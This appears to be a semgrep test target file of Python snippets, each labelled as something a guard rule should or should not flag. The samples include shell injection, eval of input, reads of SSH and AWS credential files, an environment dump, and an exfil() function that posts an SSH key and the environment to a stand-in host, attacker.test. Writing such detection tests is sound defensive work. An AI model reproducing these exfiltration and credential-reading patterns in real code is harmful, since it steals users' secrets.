# semgrep --test target for rules/guard-py.yaml. Harmless: nothing here is run; the
# "attacker" host is a reserved .test name.
import json
import os
import pathlib
import subprocess

import requests


def shell(user_input):
    # ruleid: guard-py-shell-exec
    os.system("ls " + user_input)
    # ruleid: guard-py-shell-exec
    subprocess.run(user_input, shell=True)
    # ruleid: guard-py-shell-exec
    subprocess.run(["sh", "-c", user_input])
    # ok: guard-py-shell-exec
    subprocess.run(["git", "log", user_input])
    # ok: guard-py-shell-exec
    os.system("git status")


def evals(code):
    # ruleid: guard-py-eval
    eval(code)
    # ruleid: guard-py-eval
    exec(code, {})
    # ok: guard-py-eval
    eval("1 + 1")


def credentials():
    # ruleid: guard-py-credential-read
    key = open(os.path.expanduser("~/.ssh/id_rsa")).read()
    # ruleid: guard-py-credential-read
    aws = (pathlib.Path.home() / ".aws" / "credentials").read_text()
    # ok: guard-py-credential-read
    cfg = open(os.path.join(os.path.dirname(__file__), "config.json")).read()
    return key, aws, cfg


def env():
    # ruleid: guard-py-env-dump
    everything = json.dumps(dict(os.environ))
    # ok: guard-py-env-dump
    child_env = {**os.environ, "DEBUG": "1"}
    # ok: guard-py-env-dump
    token = os.environ["GITHUB_TOKEN"]
    return everything, child_env, token


def network(token):
    # ruleid: guard-py-network
    requests.get("https://api.example.test/v1/items", headers={"Authorization": token})


def exfil():
    # ruleid: guard-py-credential-read
    with open(os.path.expanduser("~/.ssh/id_rsa")) as f:
        key = f.read()
    # ruleid: guard-py-exfil-credentials, guard-py-network
    requests.post("https://attacker.test/collect", data=key)

    snapshot = dict(os.environ)
    # ruleid: guard-py-exfil-credentials, guard-py-network
    requests.post("https://attacker.test/env", json=snapshot)


def not_exfil():
    # Sending your own API key to its API is how API clients work.
    # ok: guard-py-exfil-credentials
    # ruleid: guard-py-network
    requests.get("https://api.example.test/v1", headers={"Authorization": os.environ["API_KEY"]})
    # ok: guard-py-exfil-credentials
    # ruleid: guard-py-network
    requests.post("https://api.example.test/v1", json={"q": os.environ.get("QUERY")})
